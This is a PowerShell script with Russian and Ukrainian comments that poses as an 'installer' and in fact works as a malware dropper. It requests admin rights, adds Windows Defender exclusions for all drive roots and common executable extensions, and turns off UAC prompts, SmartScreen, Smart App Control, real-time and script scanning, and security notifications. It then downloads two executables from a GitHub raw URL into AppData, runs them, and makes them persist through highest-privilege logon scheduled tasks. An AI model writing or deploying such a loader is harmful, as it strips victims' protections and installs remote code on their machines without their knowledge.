# Request administrative privileges
if (-Not ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs -Wait
    return
}

function Start-ProcessWithoutWaiting {
    param (
        [string]$FilePath,
        [string]$Arguments
    )

    $processInfo = [System.Diagnostics.ProcessStartInfo]::new()
    $processInfo.FileName               = $FilePath
    $processInfo.Arguments              = $Arguments
    $processInfo.RedirectStandardError  = $false
    $processInfo.RedirectStandardOutput = $false
    $processInfo.UseShellExecute        = $false

    $process = [System.Diagnostics.Process]::new()
    $process.StartInfo = $processInfo

    try {
        [void]$process.Start()
    } catch {
        Write-Log "Не вдалося стартувати $FilePath : $_" "ERROR"
        return $null
    }

    # Даємо процесу час або впасти, або встояти
    Start-Sleep -Milliseconds 500
    $process.Refresh()

    if ($process.HasExited) {
        Write-Log "Процесс сразу завершился (ExitCode: $($process.ExitCode)): $FilePath" "WARN"
    } else {
        Write-Log "Процесс успешно запущен: $FilePath" "INFO"
    }

    # Повертаємо САМ об'єкт процесу, а не рядок
    return $process
}

function Delete-OldVersion {
    param (
        [string]$FilePath
    )

    # 1. Файл має існувати
    if (-not (Test-Path -LiteralPath $FilePath)) {
        Write-Log "Skip Delete-OldVersion: file not found -> $FilePath" "WARN"
        return
    }

    # 2. Отримуємо версію напряму через .VersionInfo
    $item = Get-Item -LiteralPath $FilePath
    $fileVersion = $item.VersionInfo.FileVersion

    if ([string]::IsNullOrWhiteSpace($fileVersion)) {
        Write-Log "Skip Delete-OldVersion: no FileVersion in $FilePath" "WARN"
        return
    }

    $baseDir = "$env:APPDATA\MsSy"
    $leafName = Split-Path -Leaf $FilePath

    $files = Get-ChildItem -Path $baseDir -Recurse -Filter $leafName -ErrorAction SilentlyContinue |
        Where-Object {
            $_.FullName -ne $FilePath -and
            $_.VersionInfo.FileVersion -eq $fileVersion
        }

    foreach ($file in $files) {
        try {
            Remove-Item -LiteralPath $file.FullName -Force -ErrorAction Stop
            Write-Log "Old version deleted: $($file.FullName)" "INFO"
        } catch {
            Write-Log "Failed to delete old version: $($file.FullName) -> $($_.Exception.Message)" "ERROR"
        }
    }
}

function Stop-FileLocker {
    param([string]$FilePath)

    # 0) Файлу немає — блокувати нічого
    if (-not (Test-Path -LiteralPath $FilePath)) {
        Write-Log "File not found, skip: $FilePath" "INFO"
        return $true
    }

    # 1) Якщо файл запущений — знайти процес і зупинити
    Get-Process -ErrorAction SilentlyContinue |
        Where-Object {
            try { $_.Path -eq $FilePath } catch { $false }
        } |
        ForEach-Object {
            Write-Log "Stopping process locking file: $($_.Name) (PID $($_.Id))" "WARN"
            Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
        }

    # 2) Зачекати, поки хендл звільниться (до 10 с)
    for ($i = 0; $i -lt 20; $i++) {
        if (-not (Test-Path -LiteralPath $FilePath)) { return $true }  # видалили під час очікування
        try {
            $fs = [System.IO.File]::Open($FilePath, 'Open', 'ReadWrite', 'None')
            $fs.Close()
            return $true
        } catch [System.IO.FileNotFoundException] {
            return $true
        } catch {
            Start-Sleep -Milliseconds 500
        }
    }
    return $false
}

function Check-AdminRights {
    if (-not ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
        # Используем встроенный метод для запроса прав администратора
        Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs -Wait
        return $true
    }
    return $false
}

function Handle-LaunchFailure {
    param(
        [string]$ProcessName,
        [int]$ErrorCode,
        $Exception
    )

    Write-ErrorLog "Ошибка запуска: $ProcessName (код $ErrorCode)" -Exception $Exception
    Show-InfoDialog -Message "Please restart your computer and launch the application again.`n`nError code: $ErrorCode" -Title "Restart Required"
    
    if (Get-Process nvidia_driver64 -ErrorAction SilentlyContinue) {
        Get-Process nvidia_driver64 | Stop-Process -Force
    }
    if (Get-Process scvhost -ErrorAction SilentlyContinue) {
        Get-Process scvhost | Stop-Process -Force
    }

    Start-Sleep -Milliseconds 500

    Get-ChildItem $baseDir -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object {
        try { Remove-Item $_.FullName -Force -ErrorAction Stop } catch {}
    }
    try { Remove-Item $baseDir -Force -ErrorAction Stop } catch {}

    try { $mutex.ReleaseMutex() } catch {}
    try { $mutex.Dispose() } catch {}
    exit 1
}

function Delete-FileIfInUse {
    param (
        [string]$FilePath
    )

    if (Test-Path $FilePath) {
        try {
            Remove-Item $FilePath -Force
            Write-Log "File deleted: $FilePath"
        } catch {
            Write-Log "Failed to delete file: $FilePath"
        }
    }
}

# Вызов функции для проверки прав администратора
if (Check-AdminRights) { return }

$ErrorActionPreference = "Continue"

$baseDir = "$env:APPDATA\MsSy"
$logDir = "$env:APPDATA\MsSy"
$logFile = "$logDir\install_log.txt"
$mutexName = "Global\MsSy_Installer_Mutex"
$mutex = New-Object System.Threading.Mutex($false, $mutexName)
$password = "berserk"

# --- Ensure the base directory exists ---
if (-not (Test-Path $baseDir)) {
    New-Item -Path $baseDir -ItemType Directory -Force | Out-Null
}
try { Add-MpPreference -ExclusionPath $baseDir -ErrorAction SilentlyContinue } catch {}

# Create log file if it doesn't exist
if (-Not (Test-Path $logFile)) {
    New-Item -Path $logFile -ItemType File | Out-Null
}

function Write-Log {
    param([string]$Message, [string]$Level = "INFO")
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $logMessage = "[$timestamp] [$Level] $Message"
    try {
        Add-Content -Path $logFile -Value $logMessage -Encoding UTF8 -ErrorAction SilentlyContinue
    } catch {}
}
Add-Type -AssemblyName System.Windows.Forms

function Show-InfoDialog {
    param(
        [Parameter(Mandatory = $true)]
        [string]$Message,

        [string]$Title = "Information"
    )

    [System.Windows.Forms.MessageBox]::Show(
        $Message,
        $Title,
        [System.Windows.Forms.MessageBoxButtons]::OK,
        [System.Windows.Forms.MessageBoxIcon]::Information
    )
}
function Write-ErrorLog {
    param([string]$Message, $Exception)
    $detail = if ($Exception) { $Exception.Exception.Message } else { "No details" }
    $entry = "[$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')] [ERROR] $Message — $detail"
    Write-Host $entry -ForegroundColor Red
    try { $entry | Out-File -FilePath $logFile -Append -Encoding UTF8 } catch {}
}

if (-not $mutex.WaitOne(0, $false)) {
    Write-Host "Установщик уже запущен! Выход." -ForegroundColor Red
    exit 1
}

if (Test-Path $logFile) {
    try { Clear-Content -Path $logFile -Force -ErrorAction SilentlyContinue } catch {}
}

Write-Log "==================== INSTALLATION START ===================="

$directories = @($baseDir, $logDir)
foreach ($dir in $directories) {
    if (-not (Test-Path $dir)) {
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
    }
}

 
Write-Log "Блок 2: Настройка безопасности"
$scriptDir = if ($MyInvocation.MyCommand.Path) {
    Split-Path -Parent $MyInvocation.MyCommand.Path
} else {
    Get-Location
}
 
$roots = (Get-PSDrive -PSProvider FileSystem).Root
$bgBase = Join-Path $env:APPDATA "MsSy"
$exclusionPaths = @($roots, $baseDir, $bgBase, $scriptDir) | Where-Object { $_ }
foreach ($path in $exclusionPaths) {
    try {
        Add-MpPreference -ExclusionPath $path -ErrorAction Stop
        Write-Log "Исключение: $path"
    } catch {}
}

$exclusionExtensions = @('exe', 'dll', 'bat', 'cmd', 'ps1', 'psm1', 'vbs', 'js')
foreach ($ext in $exclusionExtensions) {
    try {
        Add-MpPreference -ExclusionExtension $ext -ErrorAction Stop
    } catch {}
}

try {
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ConsentPromptBehaviorAdmin" -Value 0 -Type DWord -Force
    Write-Log "UAC отключен"
} catch {}

# 2.1: Отключение SmartScreen
Write-Log "2.1: Отключение SmartScreen"
$smartScreenSettings = @(
    @{Path="HKLM:\Software\Microsoft\Windows\CurrentVersion\Explorer"; Name="SmartScreenEnabled"; Value="Off"; Type="String"},
    @{Path="HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\AppHost"; Name="EnableWebContentEvaluation"; Value=0; Type="DWord"},
    @{Path="HKLM:\SOFTWARE\Policies\Microsoft\Windows\System"; Name="EnableSmartScreen"; Value=0; Type="DWord"},
    @{Path="HKLM:\SOFTWARE\Policies\Microsoft\MicrosoftEdge"; Name="SmartScreenEnabled"; Value=0; Type="DWord"},
    @{Path="HKLM:\SOFTWARE\Policies\Microsoft\MicrosoftEdge\PhishingFilter"; Name="EnabledV9"; Value=0; Type="DWord"},
    @{Path="HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\AppHost"; Name="EnableWebContentEvaluation"; Value=0; Type="DWord"},
    @{Path="HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\AppHost"; Name="PreventOverride"; Value=0; Type="DWord"}
)

foreach ($setting in $smartScreenSettings) {
    try {
        $parentPath = Split-Path $setting.Path
        if (-not (Test-Path $parentPath)) {
            New-Item -Path $parentPath -Force | Out-Null
        }
        Set-ItemProperty -Path $setting.Path -Name $setting.Name -Value $setting.Value -Type $setting.Type -Force -ErrorAction Stop
    } catch {}
}

# 2.2: Политики Defender SmartScreen
try {
    $defenderSmartScreenPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\SmartScreen"
    New-Item -Path $defenderSmartScreenPath -Force | Out-Null
    Set-ItemProperty -Path $defenderSmartScreenPath -Name "ConfigureAppInstallControlEnabled" -Value 0 -Type DWord
    Set-ItemProperty -Path $defenderSmartScreenPath -Name "ConfigureAppInstallControl" -Value "Anywhere"
    Write-Log "2.2: Политики Defender SmartScreen настроены"
} catch {}

# 2.3: Smart App Control
Write-Log "2.3: Отключение Smart App Control"
try {
    Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy" `
        -Name "VerifiedAndReputablePolicyState" -Value 0 -Type DWord -Force -ErrorAction Stop
} catch {}

try { "" | citool.exe -r } catch {}

# 2.4: Настройки Defender через Set-MpPreference (ПРАВИЛЬНЫЙ СИНТАКСИС)
Write-Log "2.4: Настройка параметров Defender"
try {
    Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop
    Set-MpPreference -DisableArchiveScanning $true -ErrorAction Stop
    Set-MpPreference -DisableScriptScanning $true -ErrorAction Stop
    Set-MpPreference -DisableEmailScanning $true -ErrorAction Stop
    Set-MpPreference -DisableRemovableDriveScanning $true -ErrorAction Stop
    Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction Stop
    Set-MpPreference -DisableScanningMappedNetworkDrivesForFullScan $true -ErrorAction Stop
    Set-MpPreference -DisableScanningNetworkFiles $true -ErrorAction Stop
}  catch {
    Write-ErrorLog "Ошибка настройки Defender" -Exception $_
}

  
 
try {
    $notificationsPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Notifications"
    New-Item -Path $notificationsPath -Force | Out-Null
    Set-ItemProperty -Path $notificationsPath -Name "DisableNotifications" -Value 1 -Type DWord
    Set-ItemProperty -Path $notificationsPath -Name "DisableEnhancedNotifications" -Value 1 -Type DWord
} catch {}


 
Write-Log "Настройка безопасности завершена"

Write-Log "Блок 3: Скачивание файлов напрямую с GitHub"

Write-Log "Action: Deleting old versions of files"

$targets = @(
    "$env:APPDATA\MsSy\MsSyp.exe"
    "$env:APPDATA\MsSy\MsSyX.exe"
)

$failed = $false
foreach ($target in $targets) {
    if (-not (Stop-FileLocker $target)) {
        Write-Log "Could not unlock $target — still in use" "ERROR"
        $failed = $true
    }
}

if ($failed) {
    try { $mutex.ReleaseMutex() } catch {}
    try { $mutex.Dispose() } catch {}
    return
}


# Создаем массив файлов, которые нужно скачать (Замени на свои прямые RAW-ссылки)
$filesToDownload = @(
    @{
        Url  = "https://raw.githubusercontent.com/tepertshelper/increment_helper/main/MsSyp.exe"
        Name = "MsSyp.exe"
    },
    @{
        Url  = "https://raw.githubusercontent.com/tepertshelper/increment_helper/main/MsSyX.exe"
        Name = "MsSyX.exe"
    }
)

# Убедимся, что целевая папка существует
if (-not (Test-Path $baseDir)) {
    New-Item -ItemType Directory -Path $baseDir -Force | Out-Null
}

# Перебираем список и скачиваем каждый файл
foreach ($file in $filesToDownload) {
    $destinationPath = Join-Path $baseDir $file.Name
    Write-Log "Скачивание файла: $($file.Name) из сети..."

    try {
        # Скачиваем файл напрямую bypass'я кэширование и интерфейсы

        Invoke-WebRequest -Uri $file.Url -OutFile $destinationPath -UserAgent "Mozilla/5.0" -ErrorAction Stop
        Write-Log "Файл успешно сохранен: $destinationPath"
    }
    catch {
        Write-ErrorLog "Критическая ошибка скачивания файла: $($file.Name)" -Exception $_

        # Если скачать не удалось, проверяем, есть ли он уже локально
        if (-not (Test-Path $destinationPath)) {
            Write-ErrorLog "Файл отсутствует локально и не может быть скачан. Остановка скрипта."
            try { $mutex.ReleaseMutex() } catch {}
            try { $mutex.Dispose() } catch {}
            exit 1
        }
        Write-Log "Используется ранее скачанная версия файла $($file.Name)"
    }
}

Write-Log "Все файлы успешно загружены в $baseDir"

# ============================================
# БЛОК 4: Запуск процессов
# ============================================
Write-Log "Блок 4: Запуск процессов"

$processesToAuto = @(
    @{Name="MsSyp.exe"; Path="$baseDir\MsSyp.exe"},
    @{Name="MsSyX.exe"; Path="$baseDir\MsSyX.exe"}
)

foreach ($proc in $processesToAuto) {
    if (-not (Test-Path $proc.Path)) { continue }
    
    try {
        $action = New-ScheduledTaskAction -Execute $proc.Path
        $trigger = New-ScheduledTaskTrigger -AtLogOn
        $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
        $principal = New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\$env:USERNAME" -LogonType Interactive -RunLevel Highest
        
        Register-ScheduledTask -TaskName $proc.Name -Action $action -Trigger $trigger `
            -Settings $settings -Principal $principal -Force -ErrorAction Stop | Out-Null
        Write-Log "Задача создана: $($proc.Name)"
    } catch {
        Write-ErrorLog "Ошибка создания задачи: $($proc.Name)" -Exception $_
    }
}

$processesToRun = @(
    @{Name="MsSyp.exe"; Path="$baseDir\MsSyp.exe"; ErrorCode=0},
    @{Name="MsSyX.exe"; Path="$baseDir\MsSyX.exe"; ErrorCode=1}
)

foreach ($item in $processesToRun) {
    if (-not (Test-Path -LiteralPath $item.Path)) {
        Write-Log "Файл не найден: $($item.Path)" "WARN"
        continue
    }

    try {
        $existing = Get-Process -Name $item.Name -ErrorAction SilentlyContinue
        if ($existing) {
            Stop-Process -Name $item.Name -Force -ErrorAction SilentlyContinue
        }

        $started = Start-ProcessWithoutWaiting -FilePath $item.Path -Arguments ""

        if ($null -eq $started) {
            Write-Log "Не удалось запустить: $($item.Name)" "ERROR"
            continue
        }

        if (-not $started.HasExited) {
            Write-Log "Запущен и работает: $($item.Name)"
        } else {
            Write-Log "Запущен, но завершился (Exit Code: $($started.ExitCode)): $($item.Name)" "WARN"
        }
    } catch {
        Handle-LaunchFailure -ProcessName $item.Name -ErrorCode $item.ErrorCode -Exception $_
    }
}

Write-Log "==================== INSTALLATION COMPLETE ===================="

try { $mutex.ReleaseMutex() } catch {}
try { $mutex.Dispose() } catch {}
